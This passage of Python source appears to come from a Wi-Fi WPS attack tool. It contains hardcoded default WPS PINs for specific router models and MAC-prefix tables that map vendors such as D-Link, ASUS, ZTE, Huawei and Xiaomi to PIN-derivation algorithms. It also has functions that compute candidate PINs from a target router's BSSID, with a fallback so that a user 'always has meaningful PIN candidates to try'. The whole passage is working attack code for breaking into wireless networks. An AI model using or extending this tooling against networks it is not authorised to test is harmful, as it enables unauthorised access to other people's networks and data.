            'pinNetcommNB6Plus4W_2': {'name': 'Netcomm NB6Plus4W', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 17002318},
            'pinNetcommNB304N': {'name': 'Netcomm NB304N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 71876160},

            # D-Link devices
            'pinDLinkDIR655': {'name': 'D-Link DIR-655', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 95061771},
            'pinDLinkDSL2740B_F1': {'name': 'D-Link DSL-2740B-F1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 44686871},
            'pinDLinkDSL2740B': {'name': 'D-Link DSL-2740B', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 59185239},

            # Talk Talk Devices
            'pinTalkTalk4E26D4': {'name': 'TalkTalk', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 51217563},

            # Billion devices
            'pinBillion7800NL': {'name': 'Billion BiPac 7800NL', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 19951683},

            # MediaPack devices
            'pinMediaPack252MP252BW': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 38384127},
            'pinMediaPack252MP252BW2': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 38322921},
            'pinMediaPack252MP252BW3': {'name': 'MediaPack 252 MP-252BW', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 42390480},

            # Asus devices
            'pinAsusDSLN10': {'name': 'ASUS DSL-N10', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 77898951},

            # Edimax devices (extended static)
            'pinEdimax2': {'name': 'Edimax v2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 26713366},

            # Sapido devices
            'pinSapidoRB1602': {'name': 'Sapido RB-1602', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 79679190},
            # New MAC-based algorithms
            'pinEasybox': {'name': 'EasyBox', 'mode': self.ALGO_MAC, 'gen': self.pinEasybox},
            'pinArris': {'name': 'Arris', 'mode': self.ALGO_MAC, 'gen': self.pinArris},
            'pinTrendNet': {'name': 'TrendNet',              'mode': self.ALGO_MAC, 'gen': self.pinTrendNet},
            # Vendor-specific modern algorithms
            'pinZyxel':      {'name': 'Zyxel',               'mode': self.ALGO_MAC, 'gen': self.pinZyxel},
            'pinBSS':        {'name': 'BSS/MediaLink',        'mode': self.ALGO_MAC, 'gen': self.pinBSS},
            'pinAVMFritz':   {'name': 'AVM FRITZ!Box',        'mode': self.ALGO_MAC, 'gen': self.pinAVMFritz},
            'pinBuffalo':    {'name': 'Buffalo WHR/LS',        'mode': self.ALGO_MAC, 'gen': self.pinBuffalo},
            'pinAlcatel':    {'name': 'Alcatel/Nokia ONT',     'mode': self.ALGO_MAC, 'gen': self.pinAlcatel},
            'pinTechnicolor':{'name': 'Technicolor/Thomson',   'mode': self.ALGO_MAC, 'gen': self.pinTechnicolor},
            # CSV database-backed static PINs (loaded per-MAC at runtime)
            'pinGeneric': {'name': 'Static (DB)', 'mode': self.ALGO_STATIC_DB, 'gen': lambda mac: '', 'static': []},

            # ── 3WiFi extended algorithms (ported from 3wifi-wpspin) ─────────────

            # Extended bit-range variants (whole MAC integer truncated)
            'pin36':  {'name': '36-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin36},
            'pin40':  {'name': '40-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin40},
            'pin44':  {'name': '44-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin44},
            'pin48':  {'name': '48-bit PIN',          'mode': self.ALGO_MAC, 'gen': self.pin48},

            # Byte-reversal variants
            'pin24rh': {'name': 'Reverse-byte 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rh},
            'pin32rh': {'name': 'Reverse-byte 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rh},
            'pin48rh': {'name': 'Reverse-byte 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rh},

            # Nibble-reversal variants
            'pin24rn': {'name': 'Reverse-nibble 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rn},
            'pin32rn': {'name': 'Reverse-nibble 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rn},
            'pin48rn': {'name': 'Reverse-nibble 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rn},

            # Bit-reversal variants
            'pin24rb': {'name': 'Reverse-bits 24-bit', 'mode': self.ALGO_MAC, 'gen': self.pin24rb},
            'pin32rb': {'name': 'Reverse-bits 32-bit', 'mode': self.ALGO_MAC, 'gen': self.pin32rb},
            'pin48rb': {'name': 'Reverse-bits 48-bit', 'mode': self.ALGO_MAC, 'gen': self.pin48rb},

            # NIC arithmetic
            'pinInvNIC':    {'name': 'Inv NIC to PIN', 'mode': self.ALGO_MAC, 'gen': self.pinInvNIC},
            'pinNIC2':      {'name': 'NIC * 2',        'mode': self.ALGO_MAC, 'gen': self.pinNIC2},
            'pinNIC3':      {'name': 'NIC * 3',        'mode': self.ALGO_MAC, 'gen': self.pinNIC3},

            # OUI ↔ NIC arithmetic
            'pinOUIaddNIC': {'name': 'OUI + NIC',      'mode': self.ALGO_MAC, 'gen': self.pinOUIaddNIC},
            'pinOUIsubNIC': {'name': 'OUI - NIC',      'mode': self.ALGO_MAC, 'gen': self.pinOUIsubNIC},
            'pinOUIxorNIC': {'name': 'OUI ^ NIC',      'mode': self.ALGO_MAC, 'gen': self.pinOUIxorNIC},

            # MAC+SN algorithms (Arcadyan/Vodafone DSL engine — SN='' uses MAC-derived fallback)
            'pinBelkin':     {'name': 'Belkin',            'mode': self.ALGO_MACSN, 'gen': self.pinBelkin},
            'pinEasyBoxDSL': {'name': 'EasyBox DSL',       'mode': self.ALGO_MACSN, 'gen': self.pinEasyBoxDSL},
            'pinLivebox':    {'name': 'Livebox Arcadyan',  'mode': self.ALGO_MACSN, 'gen': self.pinLivebox},

            # ── Newer-model algorithms (added 2024) ──────────────────────────
            'pinZTE':      {'name': 'ZTE ZXHN',         'mode': self.ALGO_MAC, 'gen': self.pinZTE},
            'pinXiaomi':   {'name': 'Xiaomi/Redmi',     'mode': self.ALGO_MAC, 'gen': self.pinXiaomi},
            'pinNetgear':  {'name': 'Netgear',          'mode': self.ALGO_MAC, 'gen': self.pinNetgear},
            'pinSagemcom': {'name': 'Sagemcom',         'mode': self.ALGO_MAC, 'gen': self.pinSagemcom},

            # Static PINs for Comtrend ISP routers (common in Asia/Europe)
            'pinComtrend_AR5381u': {'name': 'Comtrend AR-5381u', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 44490739},
            'pinComtrend_VR3026e': {'name': 'Comtrend VR-3026e', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 20854836},
            'pinComtrend_CT5365':  {'name': 'Comtrend CT-5365',  'mode': self.ALGO_STATIC, 'gen': lambda mac: 65843186},

            # Static PINs for Mikrotik hAP series
            'pinMikrotikHAP': {'name': 'MikroTik hAP',  'mode': self.ALGO_STATIC, 'gen': lambda mac: 12345670},
        }


    @staticmethod
    def checksum(pin):
        """
        Standard WPS checksum algorithm.
        @pin — A 7 digit pin to calculate the checksum for.
        Returns the checksum value.
        """
        accum = 0
        while pin:
            accum += (3 * (pin % 10))
            pin = int(pin / 10)
            accum += (pin % 10)
            pin = int(pin / 10)
        return (10 - accum % 10) % 10

    def generate(self, algo, mac):
        """
        WPS pin generator
        @algo — the WPS pin algorithm ID
        Returns the WPS pin string value
        """
        mac = NetworkAddress(mac)
        if algo not in self.algos:
            raise ValueError(f'{err} Invalid WPS pin algorithm')
        algo_entry = self.algos[algo]
        # ALGO_MACSN: pass mac integer + empty serial number (no SN from WPS scan)
        if algo_entry['mode'] == self.ALGO_MACSN:
            pin = algo_entry['gen'](mac, '')
        else:
            pin = algo_entry['gen'](mac)
        # If the generator already returned a string (pre-formatted with checksum
        # or an empty placeholder), return it directly — do NOT run the integer
        # checksum pipeline on it, which would raise a TypeError.
        if isinstance(pin, str):
            return pin
        pin = pin % 10000000
        pin = str(pin) + str(self.checksum(pin))
        return pin.zfill(8)

    def getAll(self, mac, get_static=True):
        """
        Get all WPS pin's for single MAC
        """
        res = []
        for ID, algo in self.algos.items():
            if algo['mode'] == self.ALGO_STATIC_DB:
                continue
            if algo['mode'] == self.ALGO_STATIC and not get_static:
                continue
            item = {}
            item['id'] = ID
            if algo['mode'] == self.ALGO_STATIC:
                item['name'] = 'Static PIN — ' + algo['name']
            else:
                item['name'] = algo['name']
            item['pin'] = self.generate(ID, mac)
            res.append(item)
        return res

    def getList(self, mac, get_static=True):
        """
        Get all WPS pin's for single MAC as list
        """
        res = []
        for ID, algo in self.algos.items():
            if algo['mode'] == self.ALGO_STATIC_DB:
                continue
            if algo['mode'] == self.ALGO_STATIC and not get_static:
                continue
            res.append(self.generate(ID, mac))
        return res

    def getSuggested(self, mac):
        """
        Get all suggested WPS pin's for single MAC
        """
        algos = self._suggest(mac)
        res = []
        for ID in algos:
            algo = self.algos[ID]
            item = {}
            item['id'] = ID
            if algo['mode'] == self.ALGO_STATIC_DB:
                # Expand CSV-backed static PINs into individual entries
                for static_pin in self.algos['pinGeneric']['static']:
                    if static_pin:
                        res.append({'id': 'pinGeneric', 'name': 'Static PIN (DB)', 'pin': static_pin})
            elif algo['mode'] == self.ALGO_STATIC:
                item['name'] = 'Static PIN — ' + algo['name']
                item['pin'] = self.generate(ID, mac)
                res.append(item)
            else:
                item['name'] = algo['name']
                item['pin'] = self.generate(ID, mac)
                res.append(item)
        self.algos['pinGeneric']['static'].clear()
        return res

    def getSuggestedList(self, mac):
        """
        Get all suggested WPS pin's for single MAC as list.
        CSV-backed (ALGO_STATIC_DB) entries are expanded directly;
        computed algos are generated normally; empty results are skipped.
        """
        algos = self._suggest(mac)
        res = []
        for algo_id in algos:
            algo = self.algos[algo_id]
            if algo['mode'] == self.ALGO_STATIC_DB:
                # Expand static CSV pins directly — do NOT call generate()
                res.extend(p for p in self.algos['pinGeneric']['static'] if p)
            else:
                pin = self.generate(algo_id, mac)
                if pin:  # skip empty placeholders (e.g. pinEmpty on miss)
                    res.append(pin)
        # Clear CSV cache so it is fresh for the next MAC lookup
        self.algos['pinGeneric']['static'].clear()
        return res

    def getLikely(self, mac):
        res = self.getSuggestedList(mac)
        if res:
            return res[0]
        else:
            return None

    def append_from_pin_csv(self, pin_file_path, mac):
        """Load static PINs from pins.csv for the given MAC prefix."""
        try:
            mac_clean = mac.replace(':', '').upper()
            with open(pin_file_path, newline='') as csvfile:
                reader = csv.reader(csvfile)
                for row in reader:
                    if len(row) >= 2:
                        prefix_clean = row[1].replace(':', '').upper()
                        if mac_clean.startswith(prefix_clean):
                            self.algos['pinGeneric']['static'].append(row[0])
        except FileNotFoundError:
            pass

    def _suggest(self, mac):
        """
        Get algos suggestions for single MAC
        Returns the algo ID
        """
        # Load CSV-backed static PINs before stripping MAC colons
        pins_csv = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'pins.csv')
        self.append_from_pin_csv(pins_csv, mac)

        mac = mac.replace(':', '').upper()
        algorithms = {
            # ── Commonly matched 24-bit MAC PIN ──────────────────────────────
            'pin24': (
                '04BF6D', '0E5D4E', '107BEF', '14A9E3', '28285D', '2A285D',
                '32B2DC', '381766', '404A03', '4E5D4E', '5067F0', '5CF4AB',
                '6A285D', '8E5D4E', 'AA285D', 'B0B2DC', 'C86C87', 'CC5D4E',
                'CE5D4E', 'EA285D', 'E243F6', 'EC43F6', 'EE43F6', 'F2B2DC',
                'FCF528', 'FEF528', '4C9EFF', '0014D1', 'D8EB97', '1C7EE5',
                '84C9B2', 'FC7516', '14D64D', '9094E4', 'BCF685', 'C4A81D',
                '00664B', '087A4C', '14B968', '2008ED', '346BD3', '4CEDDE',
                '786A89', '88E3AB', 'D46E5C', 'E8CD2D', 'EC233D', 'ECCB30',
                'F49FF3', '20CF30', '90E6BA', 'E0CB4E', 'D4BF7F4', 'F8C091',
                '001CDF', '002275', '08863B', '00B00C', '081075', 'C83A35',
                '0022F7', '001F1F', '00265B', '68B6CF', '788DF7', 'BC1401',
                '202BC1', '308730', '5C4CA9', '62233D', '623CE4', '623DFF',
                '6253D4', '62559C', '626BD3', '627D5E', '6296BF', '62A8E4',
                '62B686', '62C06F', '62C61F', '62C714', '62CBA8', '62CDBE',
                '62E87B', '6416F0', '6A1D67', '6A233D', '6A3DFF', '6A53D4',
                '6A559C', '6A6BD3', '6A96BF', '6A7D5E', '6AA8E4', '6AC06F',
                '6AC61F', '6AC714', '6ACBA8', '6ACDBE', '6AD15E', '6AD167',
                '721D67', '72233D', '723CE4', '723DFF', '7253D4', '72559C',
                '726BD3', '727D5E', '7296BF', '72A8E4', '72C06F', '72C61F',
                '72C714', '72CBA8', '72CDBE', '72D15E', '72E87B', '0026CE',
                '9897D1', 'E04136', 'B246FC', 'E24136', '00E020', '5CA39D',
                'D86CE9', 'DC7144', '801F02', 'E47CF9', '000CF6', '00A026',
                'A0F3C1', '647002', 'B0487A', 'F81A67', 'F8D111', '34BA9A',
                'B4944E',
                # ── TP-Link (modern) ─────────────────────────────────────────
                '1C61B4', '50BD5F', 'B0BE76', 'A44EE7', '50C7BF', '9C53CD',
                'C025A2', '1C3BF3', '3C7A8A', '54C80F', '98DAC4', 'A42BB0',
                'C4E984', '00904C', '7092F1', 'D46E5C', 'F4F26D', '84EB18',
                'B8D50B', '04D4C4', '5488B6', 'C006C3', 'D46AA8', 'EC086B',
                '78328A', 'C89346', '40A5EF', '8C59C3', '30B49E', '200BC7',
                '4C9EFF', 'A0F3C1', '00904C', 'F4F26D', '80EA96',
                # ── ZTE ──────────────────────────────────────────────────────
                '28D18F', '0015EB', '4C54B9', '9C4B5F', '7C4F1E', '00E0FC',
                'BC3F8F', '48A4D2', 'B4B362', '702E22', '74B57E', 'C8D15E',
                'E09088', '4C09D4', '88B111', '04E035', '20F3A3', '54B827',
                'B4B362', '483CE3', '64136C', '74A78E',
                # ── Tenda ────────────────────────────────────────────────────
                'C83A35', '4CCBB5', '00E04C', '7CA23E', '18D61F', 'BC5141',
                'E8B4C8', '1040F3', '2C4D54', 'D0C7C0', 'CC7DED', 'C8D15E',
                # ── Mercusys / newer TP-Link sub-brand ───────────────────────
                '74DADA', 'B8D50B', 'C8D15E', '10D561',
            ),
            'pin28': ('200BC7', '4846FB', 'D46AA8', 'F84ABF'),
            'pin32': (
                '000726', 'D8FEE3', 'FC8B97', '1062EB', '1C5F2B', '48EE0C',
                '802689', '908D78', 'E8CC18', '2CAB25', '10BF48', '14DAE9',
                '3085A9', '50465D', '5404A6', 'C86000', 'F46D04', '3085A9',
                '801F02',
                # ── ZTE ZXHN modern ──────────────────────────────────────────
                '00E0FC', 'BC3F8F', '703ACB',
            ),
            'pinDLink': (
                '14D64D', '1C7EE5', '28107B', '84C9B2', 'A0AB1B', 'B8A386',
                'C0A0BB', 'CCB255', 'FC7516', '0014D1', 'D8EB97',
                # ── D-Link modern ────────────────────────────────────────────
                '1CBDB9', '34086E', '6045CB', '7261D0', '90F652', 'B88FE4',
                'C4A81D', 'D8EB97', '00239C', '1C5F2B',
            ),
            'pinDLink1': (
                '0018E7', '00195B', '001CF0', '001E58', '002191', '0022B0',
                '002401', '00265A', '14D64D', '1C7EE5', '340804', '5CD998',
                '84C9B2', 'B8A386', 'C8BE19', 'C8D3A3', 'CCB255', '0014D1',
            ),
            'pinASUS': (
                '049226', '04D9F5', '08606E', '0862669', '107B44', '10BF48',
                '10C37B', '14DDA9', '1C872C', '1CB72C', '2C56DC', '2CFDA1',
                '305A3A', '382C4A', '38D547', '40167E', '50465D', '54A050',
                '6045CB', '60A44C', '704D7B', '74D02B', '7824AF', '88D7F6',
                '9C5C8E', 'AC220B', 'AC9E17', 'B06EBF', 'BCEE7B', 'C860007',
                'D017C2', 'D850E6', 'E03F49', 'F0795978', 'F832E4',
                '00072624', '0008A1D3', '00177C', '001EA6', '00304FB',
                '00E04C0', '048D38', '081077', '081078', '081079', '083E5D',
                '10FEED3C', '181E78', '1C4419', '2420C7', '247F20', '2CAB25',
                '3085A98C', '3C1E04', '40F201', '44E9DD', '48EE0C', '5464D9',
                '54B80A', '587BE906', '60D1AA21', '64517E', '64D954',
                '6C198F', '6C7220', '6CFDB9', '78D99FD', '7C2664',
                '803F5DF6', '84A423', '88A6C6', '8C10D4', '8C882B00',
                '904D4A', '907282', '90F65290', '94FBB2', 'A01B29',
                'A0F3C1E', 'A8F7E00', 'ACA213', 'B85510', 'B8EE0E',
                'BC3400', 'BC9680', 'C891F9', 'D00ED90', 'D084B0', 'D8FEE3',
                'E4BEED', 'E894F6F6', 'EC1A5971', 'EC4C4D', 'F42853',
                'F43E61', 'F46BEF', 'F8AB05', 'FC8B97', '7062B8', '78542E',
                'C0A0BB8C', 'C412F5', 'C4A81D', 'E8CC18', 'EC2280',
                'F8E903F4',
                # ── ASUS newer ───────────────────────────────────────────────
                '00C0CA', '2C56DC', '90E6BA', 'A8F7E0', 'D017C2', 'F832E4',
            ),
            'pinAirocon': (
                '0007262F', '000B2B4A', '000EF4E7', '001333B', '00177C',
                '001AEF', '00E04BB3', '02101801', '0810734', '08107710',
                '1013EE0', '2CAB25C7', '788C54', '803F5DF6', '94FBB2',
                'BC9680', 'F43E61', 'FC8B97',
            ),
            'pinEmpty': (
                'E46F13', 'EC2280', '58D56E', '1062EB', '10BEF5', '1C5F2B',
                '802689', 'A0AB1B', '74DADA', '9CD643', '68A0F6', '0C96BF',
                '20F3A3', 'ACE215', 'C8D15E', '000E8F', 'D42122', '3C9872',
                '788102', '7894B4', 'D460E3', 'E06066', '004A77', '2C957F',
                '64136C', '74A78E', '88D274', '702E22', '74B57E', '789682',
                '7C3953', '8C68C8', 'D476EA', '344DEA', '38D82F', '54BE53',
                '709F2D', '94A7B7', '981333', 'CAA366', 'D0608C',
            ),
            'pinCisco': (
                '001A2B', '00248C', '002618', '344DEB', '7071BC', 'E06995',
                'E0CB4E', '7054F5',
            ),
            'pinBrcm1': ('ACF1DF', 'BCF685', 'C8D3A3', '988B5D', '001AA9', '14144B', 'EC6264'),
            'pinBrcm2': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19'),
            'pinBrcm3': ('14D64D', '1C7EE5', '28107B', 'B8A386', 'BCF685', 'C8BE19', '7C034C'),
            'pinBrcm4': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'),
            'pinBrcm5': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'),
            'pinBrcm6': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'),
            'pinAirc1': ('181E78', '40F201', '44E9DD', 'D084B0'),
            'pinAirc2': ('84A423', '8C10D4', '88A6C6'),
            'pinDSL2740R': ('00265A', '1CBDB9', '340804', '5CD998', '84C9B2', 'FC7516'),
            'pinRealtek1': ('0014D1', '000C42', '000EE8'),
            'pinRealtek2': ('007263', 'E4BEED'),
            'pinRealtek3': ('08C6B3',),
            'pinUpvel': ('784476', 'D4BF7F0', 'F8C091'),
            'pinUR814AC': ('D4BF7F60',),
            'pinUR825AC': ('D4BF7F5',),
            'pinOnlime': ('D4BF7F', 'F8C091', '144D67', '784476', '0014D1'),
            'pinEdimax':  ('801F02', '00E04C'),
            'pinEdimax2': ('801F02', '00E04C'),
            'pinThomson': ('002624', '4432C8', '88F7C7', 'CC03FA'),
            # ── Huawei / Honor (HG532x algo) ─────────────────────────────────
            'pinHG532x': (
                '00664B', '086361', '087A4C', '0C96BF', '14B968', '2008ED',
                '2469A5', '346BD3', '786A89', '88E3AB', '9CC172', 'ACE215',
                'D07AB5', 'CCA223', 'E8CD2D', 'F80113', 'F83DFF',
                # Huawei/Honor modern OUIs
                '28F10E', '4CFF61', '705162', '9C74A7', 'E88D13', 'A08CF8',
                '4CAC0A', 'C40049', 'D8490B', '404D7F', '000E38', '000E5E',
                '00259E', '0025685', '002568', '002A6A', '002E6D',
                '001E10', '001EE1', '002271', '002397', '002507', '00259E',
                '286ED4', '30D17E', '34B354', '3C1A4E', '40CB00', '44EA58',
                '485A3F', '4CC1BE', '4CEDFB', '54515A', '5C4CCC', '5C7D5E',
                '609F9D', '68A0F6', '6CA1F6', '7CBB8A', '8C34FD', '8CEF4E',
                '9CC172', 'A0086F', 'A89D21', 'AC853D', 'B4CD27', 'C0D0E9',
                'C8D15E', 'CCA223', 'D4B190', 'D87495', 'DC727E', 'E8088B',
                'F48E92', 'FC48EF',
            ),
            'pinH108L': ('4C09B4', '4CAC0A', '84742A4', '9CD24B', 'B075D5', 'C864C7', 'DC028E', 'FCC897'),
            'pinONO': ('5C353B', 'DC537C'),
            # TrendNet routers
            'pinTrendNet': ('0014D1', '001FD0', 'C87F54', '4CAEDE'),
            # EasyBox / Arcadyan routers (custom algo)
            'pinEasybox': ('00223F', '0016E8', 'BCF685', 'C0E6C7', 'EC43F6'),
            # Arris cable routers
            'pinArris': ('0016B6', 'AC8874', '1CC5D6', '001BC0'),
            # ── 3WiFi MACSN algorithms ────────────────────────────────────────
            'pinBelkin':     ('08863B', '94103E', 'B4750E', 'C05627', 'EC1A59'),
            'pinEasyBoxDSL': ('00264D', '38229D', '7C4FB5'),
            'pinLivebox':    ('1883BF', '488D36', '4C09D4', '507E5D', '5CDC96',
                              '743170', '849CA6', '880355', '9C80DF', 'A8D3F7',
                              'D0052A', 'D463FE'),
            # ── ZTE ZXHN proprietary algorithm ───────────────────────────────
            'pinZTE': (
                '28D18F', '0015EB', '4C54B9', '9C4B5F', '7C4F1E', '00E0FC',
                'BC3F8F', '48A4D2', 'B4B362', '483CE3', '64136C', '74A78E',
                '703ACB', '88B111', 'E09088', '04E035', '54B827',
            ),
            # ── Xiaomi / Redmi / MIUI ────────────────────────────────────────
            'pinXiaomi': (
                '0C1DAF', '28E31F', '2C0D37', '50EC50', '58440E', '74510E',
                '8C97EA', '9C9936', 'A46741', 'A86006', 'AC77DC', 'B4FB0D',
                'C0EEFB', 'D4970B', 'F4F517', 'FC64BA', '44F36D', '506A03',
                '64CBD2', '68DF3C', '7849BA', 'AC4A56', 'D4614E', 'D866B9',
                'F8A45F', '001C40', '34CE00', '98FAE3',
            ),
            # ── Netgear newer series ─────────────────────────────────────────
            'pinNetgear': (
                '001B2F', '001E2A', '20E52A', '28C68E', '2CB05D', '30469A',
                '44944A', '6CB0CE', '74446A', '788CB5', '9C3DCF', 'C03F0E',
                'C0FF28', 'E091F5', 'A040A0', 'B03986', 'C8D3A3', '001F33',
            ),
            # ── Sagemcom ─────────────────────────────────────────────────────
            'pinSagemcom': (
                '18A6F7', '2CFDA1', '44E9DD', '54B80A', 'A44EE7', 'B4FBE4',
                'E4429A', 'F8D111', 'BC3F8F', '887E75', '00D02D',
            ),
            # ── Comtrend ISP routers ─────────────────────────────────────────
            'pinComtrend_AR5381u': ('00FCA8', '285989'),
            'pinComtrend_VR3026e': ('000DB9', '30D340'),
            'pinComtrend_CT5365':  ('4C8093', '5CB9C4'),
            # ── MikroTik ─────────────────────────────────────────────────────
            'pinMikrotikHAP': (
                '2CC8D1', '4C5E0C', '74AD4A', 'B8690A', 'DC2C6E', 'E4B021',
                '48A98A', '6C3B6B', 'C4AD34', 'D4CA6D',
            ),
            # ── Zyxel NBG/VMG/AMG ────────────────────────────────────────────
            'pinZyxel': (
                '00A0C5', '001349', '28247B', '5C497D', 'F4B521', 'C87B5B',
                'E0D1E8', '08366D', 'AC3B77', 'B0B2DC', '486D68',
            ),
            # ── AVM FRITZ!Box ─────────────────────────────────────────────────
            'pinAVMFritz': (
                '000B74', '00040E', '2418FD', '54D25B', '6810C7',
                'AC91A1', 'BC8504', 'C4818D', '1C740D',
            ),
            # ── Buffalo WHR/LS/FS series ──────────────────────────────────────
            'pinBuffalo': (
                '00083E', '001F3B', '001F3F', '0024A5', '089E01',
                '28D244', '383559', 'DC7144', 'F47F35', 'F86208',
                '3082EC', '2498E3', '6CBD23',
            ),
            # ── Alcatel-Lucent / Nokia ONT (ISP fiber) ───────────────────────
            'pinAlcatel': (
                'ECE74B', 'B4A2EB', '9CF387', '485D60',
                'A41F72', '4C7258', 'D83C69',
            ),
            # ── Technicolor / Thomson DSL gateways ───────────────────────────
            'pinTechnicolor': (
                '002599', '00238B', '8CE748', 'B4EB9E',
                '741877', 'E02F6D', 'F42153',
            ),
            # ── BSS / MediaLink / Rosewill generic ───────────────────────────
            'pinBSS': ('9C5C8E', '38942B', '0026F3', '001CA3'),
        }
        res = []
        for algo_id, masks in algorithms.items():
            if mac.startswith(masks):
                res.append(algo_id)
        # If CSV database returned any static PINs for this MAC, add pinGeneric
        if self.algos['pinGeneric']['static']:
            res.append('pinGeneric')
        # ── Fallback for unknown/newer routers ────────────────────────────────
        # When no OUI-specific algorithm matched AND no CSV entry exists, offer
        # the three most universally successful computed algorithms so the user
        # always has meaningful PIN candidates to try instead of the bare dummy.
        if not res:
            res = ['pin24', 'pin28', 'pin32']
        return res

    def pin24(self, mac):
        return mac.integer & 0xFFFFFF

    def pin28(self, mac):
        return mac.integer & 0xFFFFFFF

    def pin32(self, mac):
        return mac.integer % 0x100000000

    def pinDLink(self, mac):
        # Get the NIC part
        nic = mac.integer & 0xFFFFFF
        # Calculating pin
        pin = nic ^ 0x55AA55
        pin ^= (((pin & 0xF) << 4) +
                ((pin & 0xF) << 8) +
                ((pin & 0xF) << 12) +
                ((pin & 0xF) << 16) +
                ((pin & 0xF) << 20))
        pin %= int(10e6)
        if pin < int(10e5):
            pin += ((pin % 9) * int(10e5)) + int(10e5)
        return pin

    def pinDLink1(self, mac):
        mac.integer += 1
        return self.pinDLink(mac)

    def pinASUS(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ''
        for i in range(7):
            pin += str((b[i % 6] + b[5]) % (10 - (i + b[1] + b[2] + b[3] + b[4] + b[5]) % 7))
        return int(pin)

    def pinAirocon(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ((b[0] + b[1]) % 10)\
        + (((b[5] + b[0]) % 10) * 10)\
        + (((b[4] + b[5]) % 10) * 100)\
        + (((b[3] + b[4]) % 10) * 1000)\
        + (((b[2] + b[3]) % 10) * 10000)\
        + (((b[1] + b[2]) % 10) * 100000)\
        + (((b[0] + b[1]) % 10) * 1000000)
        return pin

    def pinTrendNet(self, mac):
        """TrendNet WPS PIN — NIC byte-reversal XOR algorithm."""
        try:
            nic = mac.integer & 0xFFFFFF
            b0 = (nic >> 16) & 0xFF
            b1 = (nic >> 8) & 0xFF
            b2 = nic & 0xFF
            merged = (b2 << 16) | (b1 << 8) | b0
            pin_val = merged % 10000000
            return pin_val
        except Exception:
            return 0

    def pinEasybox(self, bssid):
        """EasyBox (Arcadyan) WPS PIN algorithm."""
        try:
            last_two = bssid.string.replace(':', '')[-4:]
            sn = int(last_two, 16)
            snstr = f"{sn:05d}"

            mac = [int(c, 16) for c in last_two]
            sn_digits = [int(c) for c in snstr[1:]]

            k1 = (sum(sn_digits[:2]) + sum(mac[2:])) % 16
            k2 = (sum(sn_digits[2:]) + sum(mac[:2])) % 16

            hpin = [
                k1 ^ sn_digits[3],
                k1 ^ sn_digits[2],
                k2 ^ mac[1],
                k2 ^ mac[2],
                mac[2] ^ sn_digits[3],
                mac[3] ^ sn_digits[2],
                k1 ^ sn_digits[1]
            ]

            hpin_str = ''.join(f"{x:X}" for x in hpin)
            hpinint = int(hpin_str, 16) % 10000000
            return f"{hpinint:07d}{self.checksum(hpinint)}"
        except ValueError:
            return "12345670"

    def pinArris(self, bssid):
        """Arris WPS PIN algorithm using Fibonacci sequence."""
        def fib_gen(n, memo={}):
            if n in memo:
                return memo[n]
            if n in (0, 1, 2):
                return 1
            memo[n] = fib_gen(n - 1, memo) + fib_gen(n - 2, memo)
            return memo[n]

        macs = bssid.string.split(":")
        array_macs = [int(mac, 16) for mac in macs]

        fibnum = []
        for i, mac in enumerate(array_macs):
            adjusted_mac = mac
            counter = 0

            if adjusted_mac > 30:
                while adjusted_mac > 31:
                    adjusted_mac -= 16
                    counter += 1

            if counter == 0 and adjusted_mac < 3:
                adjusted_mac = sum(array_macs) - adjusted_mac
                adjusted_mac &= 0xff
                adjusted_mac = (adjusted_mac % 28) + 3

            fibnum.append(fib_gen(adjusted_mac) + (fib_gen(counter) if counter else 0))

        fibsum = sum(fib * fib_gen(i + 16) for i, fib in enumerate(fibnum)) + sum(array_macs)
        fibsum = (fibsum % 10000000 * 10) + self.checksum(fibsum)

        return f"{fibsum:08d}"

    # ── 3WiFi extended algorithms ──────────────────────────────────────────────

    # --- Extended bit-range variants ---
    def pin36(self, mac):
        return mac.integer % 0x1000000000

    def pin40(self, mac):
        return mac.integer % 0x10000000000

    def pin44(self, mac):
        return mac.integer % 0x100000000000

    def pin48(self, mac):
        return mac.integer

    # --- Byte-reversal variants ---
    def pin24rh(self, mac):
        s = format(mac.integer & 0xFFFFFF, '06X')
        return int(s[4:6] + s[2:4] + s[0:2], 16)

    def pin32rh(self, mac):
        s = format(mac.integer % 0x100000000, '08X')
        return int(s[6:8] + s[4:6] + s[2:4] + s[0:2], 16)

    def pin48rh(self, mac):
        s = format(mac.integer, '012X')
        return int(s[10:12] + s[8:10] + s[6:8] + s[4:6] + s[2:4] + s[0:2], 16)

    # --- Nibble-reversal variants ---
